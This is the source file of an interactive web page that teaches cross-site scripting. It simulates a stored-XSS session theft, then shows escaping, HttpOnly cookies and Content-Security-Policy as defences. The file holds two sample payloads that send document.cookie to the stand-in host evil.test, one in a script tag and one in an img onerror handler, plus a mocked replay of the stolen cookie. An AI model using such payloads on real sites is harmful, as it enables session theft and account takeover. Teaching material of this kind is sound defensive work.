import "@ui-sdk/web/button";
import "@ui-sdk/web/field";
import "@ui-sdk/web/input";
import "@ui-sdk/web/segmented-control";
import { lightCode } from "../../kit/code";
import { makeFlow } from "../../kit/flow";
import { svg, type IconName } from "../../kit/icons";
import { runner, type Runner, type Step } from "../../kit/runner";
import { esc, flash, jsonHtml, label, short } from "../../kit/util";
import { escapeHtml, findHits, parseInert, treeHtml, type Hit } from "./dom";

const byId = (id: string) => document.getElementById(id)!;
const segValue = (e: Event) => (e as CustomEvent<{ value: string | null }>).detail.value;

type Tone = "ok" | "bad" | "warn";
const ICON: Record<Tone, IconName> = { ok: "check", bad: "x", warn: "warning" };
const row = (tone: Tone, html: string, cls = "") => `<div class="check-row ${tone} ${cls}">${svg(ICON[tone])}<span>${html}</span></div>`;
const codeChip = (s: string) => `<code>${esc(short(s.replace(/\s+/g, " "), 44))}</code>`;
const ranRow = (h: Hit) => row("bad", `Runs ${h.when}: ${codeChip(h.code || "(empty)")}`);

// A fake session id for the victim, made fresh on every page load.
const SID = [...crypto.getRandomValues(new Uint8Array(4))].map((b) => b.toString(16).padStart(2, "0")).join("");

/* ---------- 01 Post a comment ---------- */
{
  const input = byId("c-input") as HTMLInputElement;
  const mode = byId("c-mode");
  const tree = byId("c-tree");
  const checks = byId("c-checks");
  let asHtml = true;
  let touched = false;

  function paint() {
    const text = input.value;
    let hits: Hit[] = [];
    if (asHtml) {
      // parsed in an inert document, never in this page
      const body = parseInert(`<li>${text}</li>`);
      hits = findHits(body);
      tree.innerHTML = treeHtml(body, hits);
    } else {
      // textContent always makes one text node, so build that tree by hand
      const box = document.createElement("div");
      const li = box.appendChild(document.createElement("li"));
      li.textContent = text;
      tree.innerHTML = treeHtml(box);
    }
    if (touched) lightCode("render", asHtml ? "html" : "text");

    if (!text) {
      checks.innerHTML = row("ok", "Write a comment, or pick one above", "quiet");
      return;
    }
    if (!asHtml) {
      checks.innerHTML = row("ok", "One text node. The tags show up as plain characters");
      return;
    }
    const scripts = hits.filter((h) => h.kind === "script");
    const live = hits.filter((h) => h.kind !== "script");
    const elements = parseInert(text).querySelectorAll("*").length;
    let html = live.map(ranRow).join("");
    if (scripts.length) html += row("warn", "A &lt;script&gt; added by innerHTML never runs. In server-rendered HTML it would");
    if (!hits.length) html += elements ? row("warn", "Real HTML now. Nothing runs yet, but anything could") : row("ok", "Plain text, nothing to run");
    checks.innerHTML = html;
  }
  input.addEventListener("input", () => {
    touched = true;
    paint();
    flash(tree);
  });
  mode.addEventListener("valuechange", (e) => {
    asHtml = (segValue(e) ?? "html") === "html";
    touched = true;
    paint();
    flash(tree);
  });
  document.querySelectorAll<HTMLElement>("#comment [data-sample]").forEach((b) => {
    b.addEventListener("action", () => {
      input.value = b.dataset.sample!;
      input.dispatchEvent(new Event("input", { bubbles: true }));
      input.focus();
    });
  });
  paint();
}

/* ---------- 02 Stored XSS ---------- */
{
  const root = byId("flow-stored");
  const flow = makeFlow(root);
  const panel = root.querySelector<HTMLElement>("[data-panel]")!;
  const SAMPLE = `<script>fetch("//evil.test/c?" + document.cookie)</script>`;
  const state = { comment: "", hits: [] as Hit[] };
  const light = (tag: string | string[] | null) => {
    lightCode("server", tag);
    lightCode("attack", tag);
  };
  const pageHtml = () =>
    `HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>Post 7</h1>\n<ul>\n  <li>Nice post!</li>\n  <li><span class="hl">${esc(state.comment)}</span></li>\n</ul>`;
  const field = () => panel.querySelector("input");

  let r: Runner;
  const steps: Step[] = [
    {
      caption: "You're the attacker. Post a comment with code in it",
      button: "Post it",
      validate() {
        const el = field()!;
        state.comment = el.value.trim();
        state.hits = findHits(parseInert(state.comment));
        const ok = state.hits.length > 0;
        el.setCustomValidity(ok ? "" : "Add a script or an on… handler, or use the sample");
        el.reportValidity();
        return ok;
      },
      enter() {
        light(null);
        flow.active("attacker");
        panel.innerHTML = `${label("New comment", ` <b>blog.test/post/7</b>`)}
          <ui-field class="field"><ui-field-label>Comment</ui-field-label><ui-input><input data-1p-ignore data-lpignore="true" data-bwignore data-form-type="other" value="${esc(state.comment)}" placeholder="Write HTML with a script in it" maxlength="160" autocomplete="off" spellcheck="false" /></ui-input></ui-field>
          <div class="samples"><ui-button data-use-sample><button type="button" class="btn btn-secondary">Use a sample attack</button></ui-button></div>`;
        const el = field()!;
        el.addEventListener("input", () => el.setCustomValidity(""));
        el.addEventListener("keydown", (e) => {
          if (e.key !== "Enter") return;
          e.preventDefault();
          r.advance();
        });
        panel.querySelector("[data-use-sample]")!.addEventListener("action", () => {
          el.value = SAMPLE;
          el.setCustomValidity("");
          el.focus();
        });
      },
    },
    {
      pending: "Posting…",
      caption: "The server saves the comment exactly as typed",
      button: "Victim opens the post",
      async enter(ctx) {
        light("save");
        flow.active("attacker");
        panel.innerHTML = `${label("Request", ` <b>POST /comments</b>`)}<pre class="json">${jsonHtml({ text: state.comment })}</pre>`;
        await flow.move(ctx, "attacker", "server", "POST /comments", "bad");
        flow.active("server");
        panel.innerHTML = `${label("Database row")}<pre class="json">${jsonHtml({ id: 31, post: 7, author: "mallory", body: state.comment }, "body")}</pre>`;
      },
    },
    {
      pending: "Loading the post…",
      caption: "The server pastes the comment straight into the page",
      button: "Render the page",
      async enter(ctx) {
        light("load");
        flow.active("victim");
        panel.innerHTML = `${label("Victim", ` <b>logged in as ana</b>`)}<pre class="json">${jsonHtml({ cookie: `sid=${SID}` })}</pre>`;
        await flow.move(ctx, "victim", "server", "GET /post/7");
        flow.active("server");
        light("render");
        panel.innerHTML = `${label("Response")}<pre class="wire">${pageHtml()}</pre>`;
        await flow.move(ctx, "server", "victim", "HTML page", "bad");
        flow.active("victim");
      },
    },
    {
      caption: "The browser can't tell it apart from blog.test's own code, so it runs",
      button: "Follow the cookie",
      async enter(ctx) {
        light("runs");
        flow.active("victim");
        const body = parseInert(state.comment);
        panel.innerHTML = `${label("What the victim's browser builds")}<pre class="dom">${treeHtml(body, state.hits)}</pre>
          <div class="reveal" style="--d:300ms">${state.hits.slice(0, 2).map(ranRow).join("")}</div>`;
        await ctx.wait(900);
        panel.insertAdjacentHTML(
          "beforeend",
          `<div class="reveal" style="margin-top:16px">${label("The script can read")}<pre class="json">${jsonHtml({ "document.cookie": `sid=${SID}` }, "document.cookie")}</pre></div>`,
        );
      },
    },
    {
      pending: "Sending…",
      caption: "The script sends the victim's session cookie to the attacker",
      button: "Use the cookie",
      async enter(ctx) {
        light("send");
        flow.active("victim");
        panel.innerHTML = `${label("Request", ` <b>GET evil.test/c</b>`)}<pre class="wire">GET /c?sid=<span class="hl">${SID}</span> HTTP/1.1\nHost: evil.test</pre>`;
        await flow.move(ctx, "victim", "evil", `sid=${SID}`, "bad");
        flow.active("evil");
        panel.insertAdjacentHTML("beforeend", `<div class="reveal" style="margin-top:16px">${label("evil.test log")}<p class="mono" style="margin:0">new cookie: sid=${SID}</p></div>`);
      },
    },
    {
      pending: "Logging in…",
      caption: "With that cookie, the attacker is ana. No password needed",
      button: "Start over",
      async enter(ctx) {
        light("use");
        flow.active("attacker");
        panel.innerHTML = `${label("Request", ` <b>GET /me</b>`)}<pre class="wire">GET /me HTTP/1.1\nHost: blog.test\nCookie: <span class="hl">sid=${SID}</span></pre>`;
        await flow.move(ctx, "attacker", "server", `Cookie: sid=${SID}`, "bad");
        flow.active("server");
        await flow.move(ctx, "server", "attacker", "200 OK", "bad");
        flow.active("attacker");
        panel.insertAdjacentHTML(
          "beforeend",
          `<div class="reveal" style="margin-top:16px">${label("Response")}<pre class="json">${jsonHtml({ user: "ana", email: "ana@blog.test" })}</pre></div>
           <div class="check-row bad reveal" style="--d:400ms">${svg("x")}<span>Session stolen. <a href="#escape">How to stop it ↓</a></span></div>`,
        );
      },
    },
  ];
  r = runner(root, steps, {
    scene(i) {
      flow.node("evil").toggleAttribute("data-dim", i < 4);
    },
  });
  r.go(0);
}

/* ---------- 03 Escape for where it lands ---------- */
{
  const input = byId("e-input") as HTMLInputElement;
  const htmlEl = byId("e-html");
  const tree = byId("e-tree");
  const checks = byId("e-checks");
  type Context = "text" | "attr" | "link";
  let where: Context = "text";
  let escaped = false;
  let touched = false;

  const TEMPLATES: Record<Context, [string, string]> = {
    text: ["<p>", "</p>"],
    attr: ['<input value="', '">'],
    link: ['<a href="', '">my site</a>'],
  };
  const isHttp = (s: string) => /^https?:\/\//i.test(s);
  const slotValue = (text: string) => {
    if (!escaped) return text;
    if (where === "link") return escapeHtml(isHttp(text) ? text : "#");
    return escapeHtml(text);
  };

  // Did the value stay where the template put it?
  function stayed(body: HTMLElement, text: string): boolean {
    const els = [...body.querySelectorAll("*")];
    if (els.length !== 1) return false;
    const el = els[0];
    if (where === "text") return el.localName === "p" && el.textContent === text;
    if (where === "attr") return el.localName === "input" && el.attributes.length === 1 && el.getAttribute("value") === text;
    return el.localName === "a" && el.attributes.length === 1;
  }

  function paint() {
    const text = input.value;
    const [pre, post] = TEMPLATES[where];
    const slot = slotValue(text);
    htmlEl.innerHTML = `${esc(pre)}<span class="ins">${esc(slot)}</span>${esc(post)}`;
    const body = parseInert(pre + slot + post);
    const hits = findHits(body);
    tree.innerHTML = treeHtml(body, hits);

    if (touched) {
      lightCode("unsafe", escaped ? null : where);
      lightCode("safe", escaped ? (where === "link" ? "link" : [where, "esc"]) : null);
    }

    if (!text) {
      checks.innerHTML = row("ok", "Write something, then switch where it lands", "quiet");
      return;
    }
    if (hits.length) {
      checks.innerHTML = hits.slice(0, 2).map(ranRow).join("");
      return;
    }
    if (escaped && where === "link" && !isHttp(text)) {
      checks.innerHTML = row("ok", "Not an http or https link, so it becomes #");
      return;
    }
    const ok = stayed(body, where === "link" ? slot : text);
    const place = { text: "plain text inside the &lt;p&gt;", attr: "inside the value", link: "a normal link" }[where];
    checks.innerHTML = ok ? row("ok", `Stays ${place}`) : row("warn", "Broke out of its spot. Nothing runs yet, but it could");
  }

  input.addEventListener("input", () => {
    touched = true;
    paint();
  });
  byId("e-context").addEventListener("valuechange", (e) => {
    where = (segValue(e) ?? where) as Context;
    touched = true;
    paint();
    flash(htmlEl);
  });
  byId("e-escape").addEventListener("valuechange", (e) => {
    escaped = segValue(e) === "on";
    touched = true;
    paint();
    flash(htmlEl);
  });
  paint();
}

/* ---------- 04 HttpOnly and CSP ---------- */
{
  const headersEl = byId("d-headers");
  const commentEl = byId("d-comment");
  const checks = byId("d-checks");
  const status = byId("d-status");
  const COMMENT = `<img src="x" onerror="fetch('https://evil.test/c?' + document.cookie)">`;
  let httpOnly = false;
  let csp = false;
  let touched = false;

  const body = parseInert(COMMENT);
  commentEl.innerHTML = treeHtml(body, findHits(body));

  function paint() {
    const cookie = `Set-Cookie: sid=${SID}; Secure${httpOnly ? '<span class="add">; HttpOnly</span>' : ""}`;
    const policy = csp ? `\n<span class="add">Content-Security-Policy: script-src 'self'</span>` : "";
    headersEl.innerHTML = `HTTP/1.1 200 OK\nContent-Type: text/html\n${cookie}${policy}`;

    let html: string;
    let verdict: [Tone, string];
    if (csp) {
      html = row("ok", "Refused to run the inline handler: script-src 'self'");
      verdict = ["ok", "Blocked. Nothing ran"];
    } else {
      html = row("bad", "The onerror handler runs");
      if (httpOnly) {
        html += row("ok", `<code>document.cookie</code> is "" because sid is HttpOnly`);
        html += row("warn", "No cookie to steal, but the script can still post as the victim");
        verdict = ["warn", "Cookie safe, page still hijacked"];
      } else {
        html += row("bad", `<code>document.cookie</code> is "sid=${SID}"`);
        html += row("bad", "The cookie goes to evil.test");
        verdict = ["bad", "Session stolen"];
      }
    }
    checks.innerHTML = html;
    status.className = `status ${verdict[0]}`;
    status.innerHTML = `${svg(ICON[verdict[0]])}${verdict[1]}`;

    if (touched) {
      lightCode("headers", ["cookie", ...(httpOnly ? ["httponly"] : []), ...(csp ? ["csp"] : [])]);
      lightCode("payload", csp ? null : httpOnly ? ["run", "read"] : ["run", "read", "send"]);
    }
  }

  byId("d-cookie").addEventListener("valuechange", (e) => {
    httpOnly = segValue(e) === "httponly";
    touched = true;
    paint();
    flash(headersEl);
  });
  byId("d-csp").addEventListener("valuechange", (e) => {
    csp = segValue(e) === "on";
    touched = true;
    paint();
    flash(headersEl);
  });
  paint();
}
